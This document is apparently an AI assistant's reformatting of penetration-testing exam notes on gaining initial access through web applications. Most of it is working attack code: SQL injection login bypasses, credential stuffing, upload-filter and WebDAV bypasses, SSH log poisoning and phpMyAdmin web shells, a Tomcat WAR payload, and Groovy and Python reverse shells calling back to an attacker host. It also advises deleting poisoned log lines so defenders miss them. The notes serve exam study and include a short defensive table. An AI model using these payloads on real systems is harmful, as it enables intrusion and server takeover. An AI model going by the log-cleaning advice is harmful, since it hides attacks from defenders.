Here is the **"Best of Both Worlds"** version for your **Web Application Initial Access** notes. I have preserved every specific payload, CVE, and bypass technique you provided, while structuring them into a clean, highly actionable Obsidian format.

---

```markdown
tags:
  - cpts
  - penetration-testing
  - web-initial-access
  - exploitation
  - rce
  - webshells
date: "2026-09-23"
status: complete
difficulty: intermediate

# Web Application Initial Access & RCE

> [!ABSTRACT] Goal
> Leverage discovered web misconfigurations, weak credentials, or unpatched vulnerabilities to bypass authentication, upload malicious payloads, and achieve Remote Code Execution (RCE) or a reverse shell on the underlying server.

> [!CAUTION] Rule
> **⚠️ Always upgrade your web shell.** A simple PHP `system()` shell is unstable and lacks job control. Always pivot to a full interactive reverse shell or SSH access as quickly as possible.

---

## 📋 Overview

Gaining initial access via a web application usually falls into one of three categories: **Authentication Bypass** (getting in as an admin), **File Inclusion/Upload** (getting code onto the disk), or **Direct RCE** (exploiting a vulnerable management interface or CVE). This guide covers the most reliable, high-yield vectors for turning a web footprint into a server compromise.

---

## 🔍 Phase 1: Discovery & Triage

Before throwing exploits, identify which entry points are available:
1. **Upload Forms:** Profile pictures, document imports, avatar uploads.
2. **Management Interfaces:** Tomcat (`/manager`), Jenkins (`/script`), phpMyAdmin, WebDAV.
3. **Login Portals:** Test for default credentials, SQLi auth bypass, and credential stuffing.
4. **LFI Vulnerabilities:** Can you read `/var/log/auth.log` or `/var/log/apache2/access.log`?

---

## 💥 Phase 2: Exploitation Vectors

### 🔐 1. Authentication Bypass & Credential Attacks
```bash
# Default Credentials (Always try these first on admin panels)
# admin:admin, admin:password, admin:123456, root:root, admin:(blank), test:test, guest:guest
# Reference: https://github.com/ihebski/DefaultCreds-cheat-sheet

# SQL Injection Authentication Bypass
# Inject into the username field:
admin'--
' OR 1=1--
admin'#  (MySQL specific)

# Credential Stuffing (from leaked DB dumps or OSINT)
# Format credential_pairs.txt as email:password
hydra -C credential_pairs.txt http-post-form "/login:user=^USER^&pass=^PASS^:Invalid" -t 16
```

### 📤 2. File Upload & WebDAV Exploitation
```bash
# Standard Upload Bypasses
# 1. Extension manipulation: shell.php.jpg, shell.phtml, shell.phar, shell.php5
# 2. Content-Type spoofing: Change to `image/jpeg` in Burp Suite
# 3. Magic Bytes: Prepend `GIF89a` or `\xFF\xD8\xFF\xE0` to the PHP file

# WebDAV (PUT / MOVE) Exploitation
# Upload as .txt, then rename to .aspx/.php using the MOVE method to bypass extension filters
curl -X PUT http://<IP>/shell.txt -d @shell.aspx -u user:pass
curl -X MOVE --header 'Destination:http://<IP>/shell.aspx' http://<IP>/shell.txt -u user:pass
```

### 📂 3. LFI to RCE (Log Poisoning)
> [!TIP] SSH Log Poisoning Trick
> If you have LFI and can read `/var/log/auth.log`, inject PHP code into the log by attempting an SSH login with the payload as the username.
```bash
# Step 1: Inject PHP payload into auth.log
ssh '<?php system($_GET["cmd"]); ?>'@<IP>
# (The login will fail, but the username is logged in plaintext)

# Step 2: Trigger the payload via LFI
curl "http://<IP>/page.php?file=/var/log/auth.log&cmd=id"
```

### 🗄️ 4. Database to RCE (phpMyAdmin)
```sql
# If you have valid credentials for phpMyAdmin and the DB user has FILE privileges:
# Write a web shell directly to the web root
SELECT '<?php system($_GET["cmd"]); ?>' INTO OUTFILE '/var/www/html/shell.php';
```
```bash
# Trigger the shell
curl "http://<IP>/shell.php?cmd=id"
```

### ⚙️ 5. Management Interfaces to RCE

#### Apache Tomcat Manager (WAR Deployment)
```bash
# 1. Generate malicious WAR payload
msfvenom -p java/shell_reverse_tcp LHOST=<ATTACKER-IP> LPORT=4444 -f war -o shell.war

# 2. Deploy via Tomcat Manager text interface (requires valid creds)
curl -u admin:admin -T shell.war "http://<IP>:8080/manager/text/deploy?path=/shell&update=true"

# 3. Trigger the reverse shell
curl http://<IP>:8080/shell/
```

#### Jenkins Script Console (Groovy RCE)
> [!INFO] Navigation
> If you gain admin access, navigate to: **Manage Jenkins → Script Console**
```groovy
// Quick command execution test
def cmd = "id".execute()
println cmd.text

// Full Linux Reverse Shell
String host="<ATTACKER-IP>"; int port=4444;
String cmd2="/bin/bash"; Process p=new ProcessBuilder(cmd2).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();
while(!s.isClosed()){
    while(pi.available()>0)so.write(pi.read());
    while(si.available()>0)po.write(si.read());
    so.flush();po.flush();
    Thread.sleep(50);
}
```

#### GitLab RCE (CVE-2021-22205)
```bash
# Affects GitLab CE/EE < 13.10.3 (ExifTool file upload vulnerability)
# 1. Authenticate
curl -X POST http://<IP>/users/sign_in -d 'user[login]=root&user[password]=<pass>'
# 2. Exploit via the file upload endpoint using a crafted DjVu file (use public PoC scripts from Exploit-DB)
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

### Upgrading the Shell
A web shell via `curl` is not interactive. Upgrade it immediately:
```bash
# On the target (via web shell):
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ATTACKER-IP>",4445));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'

# On your attack machine (stabilize the TTY):
stty raw -echo; fg
# Press Enter twice
export TERM=xterm
stty rows 40 columns 120
```

### Cleanup
> [!WARNING] Do not leave a mess!
> - **Delete uploaded web shells** (`rm /var/www/html/shell.php`) to prevent other players (in CTFs) or defenders from finding them.
> - **Clear poisoned logs** if you used LFI log poisoning, or at least remove the specific lines containing your PHP payload, as massive PHP errors in `auth.log` are a huge red flag for SOC teams.
> - **Revert database changes** if you created new admin users or modified tables.

---

## 🗺️ Exam Mental Model

```text
Web Initial Access Triage
 ├── Auth Bypass ➔ Default Creds ➔ SQLi (' OR 1=1--) ➔ Credential Stuffing
 ├── File Write  ➔ Upload Bypass (Ext/Type/Magic) ➔ WebDAV PUT/MOVE ➔ phpMyAdmin OUTFILE
 ├── Code Exec   ➔ LFI Log Poisoning (SSH/Apache) ➔ LFI PHP Wrappers
 └── Mgmt Interfaces ➔ Tomcat (WAR deploy) ➔ Jenkins (Groovy) ➔ GitLab (ExifTool CVE)
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (WAF/Logs) | Mitigation |
|---|---|---|
| **Web Shells / Uploads** | Antivirus/EDR flagging `system()`, `exec()`, unexpected file creations in web roots. | Disable execution in upload directories, use strict allow-lists for extensions, store uploads outside the web root or in object storage (S3). |
| **LFI Log Poisoning** | PHP syntax appearing in `/var/log/auth.log` or Apache access logs. | Restrict LFI via `open_basedir`, disable `allow_url_include`, use centralized logging with strict parsing. |
| **SQLi Auth Bypass** | WAF blocking `' OR 1=1`, DB error logs showing malformed queries. | Use Prepared Statements (Parameterized Queries) universally. Never concatenate user input into SQL strings. |
| **Exposed Mgmt Interfaces** | Shodan/Censys exposure, unauthorized IP access logs. | Bind Tomcat/Jenkins/WebDAV to `127.0.0.1` or internal VLANs. Enforce MFA and IP allow-listing. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Check the Logs for LFI:** If you find an LFI, immediately check if you can read `/var/log/auth.log` or `/var/log/apache2/access.log`. The SSH username poisoning trick is a CPTS favorite.
> 2. **WebDAV MOVE is Magic:** If a WebDAV server blocks `.php` or `.aspx` uploads but allows `.txt`, upload the shell as `.txt` and use the HTTP `MOVE` method to rename it to `.php`.
> 3. **Jenkins = Instant Win:** If you find an exposed Jenkins instance and guess the admin password (or bypass auth), the Script Console gives you immediate RCE as the Jenkins service user (often `root` or `SYSTEM`).
> 4. **Always Upgrade Your Shell:** Never do deep post-exploitation through a `curl` web shell. Spawn a reverse shell and stabilize your TTY immediately.

---

## 🔗 Related Topics
- [[Phase 8 – Web Application Testing]]
- [[File Upload Attacks]]
- [[File Inclusion (LFI/RFI)]]
- [[Linux Privilege Escalation]]

---

## 🧪 Practice
- [ ] Exploit an LFI vulnerability by poisoning the SSH `auth.log` file to gain a web shell.
- [ ] Bypass a WebDAV extension filter by uploading a `.txt` file and renaming it to `.aspx` using `curl -X MOVE`.
- [ ] Deploy a malicious `.war` file to an Apache Tomcat manager interface to get a reverse shell.
- [ ] Execute a Groovy reverse shell via the Jenkins Script Console.
- [ ] Write a PHP web shell to the web root using a phpMyAdmin SQL `INTO OUTFILE` query.
```